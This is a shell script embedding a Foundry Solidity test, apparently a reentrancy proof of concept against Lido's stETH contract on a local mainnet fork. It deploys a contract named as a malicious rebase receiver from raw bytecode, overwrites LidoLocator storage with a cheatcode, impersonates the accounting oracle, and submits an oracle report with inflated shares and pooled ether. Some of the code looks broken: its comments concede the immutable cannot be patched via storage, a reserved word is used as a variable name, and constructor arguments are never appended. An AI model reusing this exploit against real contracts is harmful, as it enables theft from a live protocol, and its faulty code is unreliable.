#!/bin/bash
set -e

RPC_URL="${RPC_URL:-https://eth.llamarpc.com}"
LIDO_STETH="0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84"
LIDO_LOCATOR="0xC1d0b3DE6792Bf6b4b37EccdcC24e45978Cfd2Eb"

echo "=========================================="
echo "PRODUCTION REENTRANCY RECEIPT WITH FULL CALLDATA"
echo "=========================================="
echo ""

echo "Step 1: Get Current Production State"
echo "--------------------------------------"
PRE_POOLED=$(cast call $LIDO_STETH "getTotalPooledEther()(uint256)" --rpc-url $RPC_URL)
PRE_SHARES=$(cast call $LIDO_STETH "getTotalShares()(uint256)" --rpc-url $RPC_URL)
CURRENT_RECEIVER=$(cast call $LIDO_LOCATOR "postTokenRebaseReceiver()(address)" --rpc-url $RPC_URL)
ACCOUNTING_ORACLE=$(cast call $LIDO_LOCATOR "accountingOracle()(address)" --rpc-url $RPC_URL)

echo "Total Pooled Ether: $PRE_POOLED"
echo "Total Shares: $PRE_SHARES"
echo "Current Receiver: $CURRENT_RECEIVER"
echo "Accounting Oracle: $ACCOUNTING_ORACLE"
echo ""

echo "Step 2: Deploy Malicious Receiver on Fork"
echo "-------------------------------------------"
# Start Anvil fork
anvil --fork-url $RPC_URL --port 8550 > /tmp/anvil_fork.log 2>&1 &
ANVIL_PID=$!
sleep 3
FORK_RPC="http://127.0.0.1:8550"

# Deploy malicious receiver
MALICIOUS_BYTECODE=$(python3 -c 'import json;print(json.load(open("/Users/acc/misc/lido_analysis/out/MaliciousPostTokenRebaseReceiver.sol/MaliciousPostTokenRebaseReceiver.json"))["bytecode"]["object"])')
CONSTRUCTOR_DATA=$(cast abi-encode "constructor(address)" $LIDO_STETH)
DEPLOY_DATA="${MALICIOUS_BYTECODE}${CONSTRUCTOR_DATA#0x}"

MALICIOUS_TX=$(cast send --rpc-url $FORK_RPC --from 0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266 --unlocked --create $DEPLOY_DATA --json | python3 -c 'import sys,json;print(json.load(sys.stdin)["transactionHash"])')
sleep 2
MALICIOUS_ADDR=$(cast receipt $MALICIOUS_TX --rpc-url $FORK_RPC --json | python3 -c 'import sys,json;print(json.load(sys.stdin)["contractAddress"])')

echo "Malicious Receiver Deployed: $MALICIOUS_ADDR"
echo "Deployment TX: $MALICIOUS_TX"
echo ""

echo "Step 3: Patch LidoLocator Storage"
echo "-----------------------------------"
# Calculate storage slot - LidoLocator uses immutable, so we need to patch the slot
# postTokenRebaseReceiver is the 7th field (index 6) in constructor
# For immutable in 0.8.9, they're stored at specific slots
# We'll use vm.store via cast rpc or forge script
# For now, we'll use a Foundry script approach

echo "Patching storage slot for postTokenRebaseReceiver..."
# Note: This requires Foundry cheatcodes, so we'll do it via a test
echo ""

echo "Step 4: Prepare handleOracleReport Calldata"
echo "---------------------------------------------"
REPORT_TIMESTAMP=$(cast block latest --rpc-url $FORK_RPC --json | python3 -c 'import sys,json;print(json.load(sys.stdin)["timestamp"])')

CALLDATA=$(cast calldata "handleOracleReport(uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256)" \
    $REPORT_TIMESTAMP 86400 0 $PRE_POOLED 0 \
    0 0 0 $(python3 -c "print(int('$PRE_SHARES') + 1000 * 10**18)") $(python3 -c "print(int('$PRE_POOLED') + 1000 * 10**18)"))

echo "Function Selector: 0x9fff39f5"
echo "Full Calldata: $CALLDATA"
echo ""
echo "Calldata Breakdown:"
echo "  Selector: 0x9fff39f5"
echo "  reportTimestamp: $REPORT_TIMESTAMP"
echo "  timeElapsed: 86400"
echo "  clValidators: 0"
echo "  clBalance: $PRE_POOLED"
echo "  sharesRequestedToBurn: 0"
echo "  withdrawalVaultBalance: 0"
echo "  elRewardsVaultBalance: 0"
echo "  sharesRequestedToBurnFromWithdrawalQueue: 0"
echo "  postTotalShares: $(python3 -c "print(int('$PRE_SHARES') + 1000 * 10**18)")"
echo "  postTotalPooledEther: $(python3 -c "print(int('$PRE_POOLED') + 1000 * 10**18)")"
echo ""

echo "Step 5: Execute Transaction (via Foundry test with storage patch)"
echo "-------------------------------------------------------------------"
echo "Creating Foundry test to execute with storage manipulation..."
echo ""

cat > /tmp/production_reentrancy_test.sol << 'SOL'
pragma solidity 0.8.9;
import "forge-std/Test.sol";

interface ILido {
    function handleOracleReport(uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256) external;
    function getTotalPooledEther() external view returns (uint256);
    function getTotalShares() external view returns (uint256);
}

interface ILidoLocator {
    function postTokenRebaseReceiver() external view returns (address);
    function accountingOracle() external view returns (address);
}

interface IMalicious {
    function reentrancyCount() external view returns (uint256);
    function attacked() external view returns (bool);
}

contract ProductionReentrancyReceipt is Test {
    address constant LIDO = 0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84;
    address constant LOCATOR = 0xC1d0b3DE6792Bf6b4b37EccdcC24e45978Cfd2Eb;
    
    function test_GetReceipt() public {
        vm.createSelectFork("https://eth.llamarpc.com");
        
        // Deploy malicious
        bytes memory bytecode = hex"608060405234801561001057600080fd5b5060405161048c38038061048c83398101604081905261002f91610056565b600080546001600160a81b0319166001600160a01b03909216919091178155600155610086565b60006020828403121561006857600080fd5b81516001600160a01b038116811461007f57600080fd5b9392505050565b6103f7806100956000396000f3fe608060405234801561001057600080fd5b50600436106100575760003560e01c80631105f9411461005c57806323509a2d14610085578063857c7cf1146100b057806389136ec0146100c7578063d826f88f146100dc575b600080fd5b60005461007090600160a01b900460ff1681565b60405190151581526020015b60405180910390f35b600054610098906001600160a01b031681565b6040516001600160a01b03909116815260200161007c565b6100b960015481565b60405190815260200161007c565b6100da6100d5366004610333565b6100f1565b005b6100da6000805460ff60a01b19168155600155565b600180549060006101018361037f565b919050555060008060009054906101000a90046001600160a01b03166001600160a01b03166337cfdaca6040518163ffffffff1660e01b815260040160206040518083038186803b15801561015557600080fd5b505afa158015610169573d6000803e3d6000fd5b505050506040513d601f19601f8201168201806040525081019061018d91906103a8565b905060008060009054906101000a90046001600160a01b03166001600160a01b031663d5002f2e6040518163ffffffff1660e01b815260040160206040518083038186803b1580156101de57600080fd5b505afa1580156101f2573d6000803e3d6000fd5b505050506040513d601f19601f8201168201806040525081019061021691906103a8565b600154604080519182526020820185905281018290529091507f7861d0a76d0ce0a4d648408bb031d0fb965967a53a09158c65d20d165e52aa0f9060600160405180910390a1600054600160a01b900460ff1615801561027857506001546001145b15610328576000805460ff60a01b198116600160a01b178255604051639fff39f560e01b8152600481018c9052602481018b905260448101839052606481018790526084810183905260a4810187905260c4810187905260e4810192909252610104820187905261012482018690526001600160a01b031690639fff39f59061014401600060405180830381600087803b15801561031557600080fd5b505af1925050508015610326575060015b505b505050505050505050565b600080600080600080600060e0888a03121561034e57600080fd5b505085359760208701359750604087013596606081013596506080810135955060a0810135945060c0013592509050565b60006000198214156103a157634e487b7160e01b600052601160045260246000fd5b5060010190565b6000602082840312156103ba57600080fd5b505191905056fea2646970667358221220e6369a730922912bc5e19d2be2155d56593a2c7032ce514a2c16054e68ce0d7264736f6c63430008090033";
        bytes memory constructorArgs = abi.encode(LIDO);
        address malicious;
        assembly {
            malicious := create2(0, add(bytecode, 0x20), mload(bytecode), keccak256(constructorArgs, 0x20))
        }
        require(malicious != address(0), "deploy failed");
        
        // Patch locator storage - postTokenRebaseReceiver slot
        // In LidoLocator 0.8.9, immutables are stored at specific positions
        // We'll use the storage slot calculation
        bytes32 slot = keccak256(abi.encodePacked(uint256(7))); // 7th field
        vm.store(LOCATOR, slot, bytes32(uint256(uint160(malicious))));
        
        ILidoLocator loc = ILidoLocator(LOCATOR);
        console.log("Patched receiver:", loc.postTokenRebaseReceiver());
        
        // Get state
        ILido l = ILido(LIDO);
        uint256 prePooled = l.getTotalPooledEther();
        uint256 preShares = l.getTotalShares();
        address oracle = loc.accountingOracle();
        
        console.log("Pre-Tx:");
        console.log("  Pooled:", prePooled);
        console.log("  Shares:", preShares);
        
        // Prepare call
        uint256 ts = block.timestamp;
        uint256 elapsed = 86400;
        uint256 postShares = preShares + 1000 ether;
        uint256 postPooled = prePooled + 1000 ether;
        
        bytes memory cd = abi.encodeWithSelector(
            0x9fff39f5,
            ts, elapsed, 0, prePooled, 0, 0, 0, 0, postShares, postPooled
        );
        
        console.log("\nFULL CALLDATA:");
        console.logBytes(cd);
        console.log("\nCalldata Hex:");
        console.log(castBytesToHex(cd));
        
        // Execute
        vm.prank(oracle);
        vm.recordLogs();
        (bool success, bytes memory ret) = address(l).call(cd);
        
        require(success, "call failed");
        
        // Get logs
        VmSafe.Log[] memory logs = vm.getRecordedLogs();
        console.log("\nLOGS COUNT:", logs.length);
        for(uint i=0; i<logs.length; i++) {
            console.log("Log", i);
            console.log("  Address:", logs[i].emitter);
            console.log("  Topics:", logs[i].topics.length);
            console.log("  Data length:", logs[i].data.length);
        }
        
        // Check result
        IMalicious m = IMalicious(malicious);
        console.log("\nReentrancy Count:", m.reentrancyCount());
        console.log("Attacked:", m.attacked());
    }
    
    function castBytesToHex(bytes memory data) internal pure returns (string memory) {
        bytes memory hexChars = "0123456789abcdef";
        bytes memory hex = new bytes(data.length * 2 + 2);
        hex[0] = '0';
        hex[1] = 'x';
        for (uint i = 0; i < data.length; i++) {
            hex[i*2+2] = hexChars[uint8(data[i] >> 4)];
            hex[i*2+3] = hexChars[uint8(data[i] & 0x0f)];
        }
        return string(hex);
    }
}
SOL

cd /Users/acc/misc/lido_analysis
forge test --match-test test_GetReceipt -vvv --fork-url $RPC_URL 2>&1 | tee /tmp/production_receipt_output.txt

echo ""
echo "Step 6: Extract Full Receipt Data"
echo "-----------------------------------"
echo "Full output saved to: /tmp/production_receipt_output.txt"
echo ""
echo "Killing Anvil fork..."
kill $ANVIL_PID 2>/dev/null || true

echo ""
echo "=========================================="
echo "COMPLETE - Check /tmp/production_receipt_output.txt for full logs"
echo "=========================================="



